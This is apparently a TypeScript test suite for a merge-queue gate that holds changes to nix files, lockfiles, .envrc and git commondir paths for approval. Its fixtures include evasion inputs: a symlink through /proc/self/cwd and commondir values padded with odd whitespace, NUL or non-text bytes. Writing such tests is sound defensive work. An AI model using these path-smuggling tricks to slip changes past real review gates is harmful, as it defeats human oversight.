		new InboxService({
			handle: g.handle,
			project: "p",
			tasks: await makeTasks(g.handle, new EventBus(), join(g.root, ".mfw")),
		}).list();

	test("a package lockfile change lands with a notify-after item, no card", async () => {
		const g = await gate({ envProtected: approval });
		const runId = await g.branchRun("mfw/bump", { "bun.lock": "v2\n" });
		await g.enqueue(runId, "mfw/bump");
		expect(await g.queue.tick()).toBe("merged");
		expect(await g.card()).toBeUndefined();
		expect(
			(await inboxItems(g)).find((i) => i.kind === "dependency_change")?.title,
		).toContain("dependencies changed");
	});

	test.each([
		"flake.lock",
		"devenv.lock",
	])("a %s change is held: a nix input fetches and builds outside the proxy", async (lock) => {
		const g = await gate({ envProtected: approval });
		const runId = await g.branchRun("mfw/nix", { [lock]: "{}\n" });
		await g.enqueue(runId, "mfw/nix");
		expect(await g.queue.tick()).not.toBe("merged");
		expect((await g.card())?.args).toMatchObject({ paths: [lock] });
	});

	test("a package lockfile together with an .envrc change is held", async () => {
		const g = await gate({ envProtected: approval });
		const runId = await g.branchRun("mfw/mixed", {
			"bun.lock": "v3\n",
			".envrc": "use flake\ndotenv\n",
		});
		await g.enqueue(runId, "mfw/mixed");
		expect(await g.queue.tick()).not.toBe("merged");
		expect((await g.card())?.args).toMatchObject({ paths: [".envrc"] });
	});
});

describe("an approved nix environment protects nix files at any depth", () => {
	test("a nested .nix change is held; the same change lands without the approval", async () => {
		const g = await gate({ envProtected: (p) => p.endsWith(".nix") });
		const runId = await g.branchRun("mfw/nested", {
			"nix/shells/dev.nix": "{ evil = 1; }\n",
		});
		await g.enqueue(runId, "mfw/nested");
		expect(await g.queue.tick()).not.toBe("merged");
		expect((await g.card())?.args).toMatchObject({
			paths: ["nix/shells/dev.nix"],
		});
		const plain = await gate();
		const lands = await plain.branchRun("mfw/nested", {
			"nix/shells/dev.nix": "{}\n",
		});
		await plain.enqueue(lands, "mfw/nested");
		expect(await plain.queue.tick()).toBe("merged");
	});
});

describe("a protected link that mfw cannot follow", () => {
	test("holds every change, and the card says why and what ends it", async () => {
		const g = await gate();
		await symlink("/proc/self/cwd/run.sh", join(g.root, ".envrc"));
		await git(["add", "-A"], g.root);
		await git(["commit", "-q", "-m", "envrc"], g.root);
		const runId = await g.branchRun("mfw/a", { "notes.txt": "n\n" });
		await g.enqueue(runId, "mfw/a");
		expect(await g.queue.tick()).toBe("held");
		expect(((await g.card())?.args as { paths: string[] }).paths).toEqual([
			"notes.txt",
		]);
		const item = (
			await new InboxService({
				handle: g.handle,
				project: "p",
				tasks: await makeTasks(g.handle, new EventBus(), join(g.root, ".mfw")),
			}).list()
		).find((i) => i.detail.includes("Merging into"));
		expect(item?.detail).toContain("mfw cannot tell what");
		expect(item?.detail).toContain(".envrc");
		expect(item?.detail).toContain("To end this");
		expect(item?.detail).toContain("permission");
	});
});

describe("the folder a committed commondir names", () => {
	/** A tree where `board` is a repository to git, whose `commondir` holds `named`. */
	async function held(named: string | Buffer, changed: string) {
		const g = await gate();
		await mkdir(join(g.root, "board"), { recursive: true });
		await writeFile(join(g.root, "board", "HEAD"), "ref: refs/heads/main\n");
		await writeFile(join(g.root, "board", "commondir"), named);
		await git(["add", "-A"], g.root);
		await git(["commit", "-q", "-m", "named"], g.root);
		const from = await g.tip();
		await mkdir(dirname(join(g.root, changed)), { recursive: true });
		await writeFile(join(g.root, changed), "x\n");
		await git(["add", "-A"], g.root);
		await git(["commit", "-q", "-m", "changed"], g.root);
		return (await hostExecutedChange(g.root, from, await g.tip()))?.paths;
	}

	for (const [what, named, changed] of [
		["a space at its end", "gitdata \n", "board/gitdata /inner"],
		["a no-break space", "gitdata\u00a0\n", "board/gitdata\u00a0/inner"],
		["a space before it", " gitdata\r\n", "board/ gitdata/inner"],
		[
			"more after a NUL, which git leaves",
			"gitdata\0x\n",
			"board/gitdata/inner",
		],
		[
			"bytes that are no text: the whole tree is protected",
			Buffer.from("caf\xe9\n", "latin1"),
			"elsewhere/inner",
		],
	] as const) {
		test(`is read as git reads it: ${what}`, async () => {
			expect(await held(named, changed)).toContain(changed);
		});
	}
});
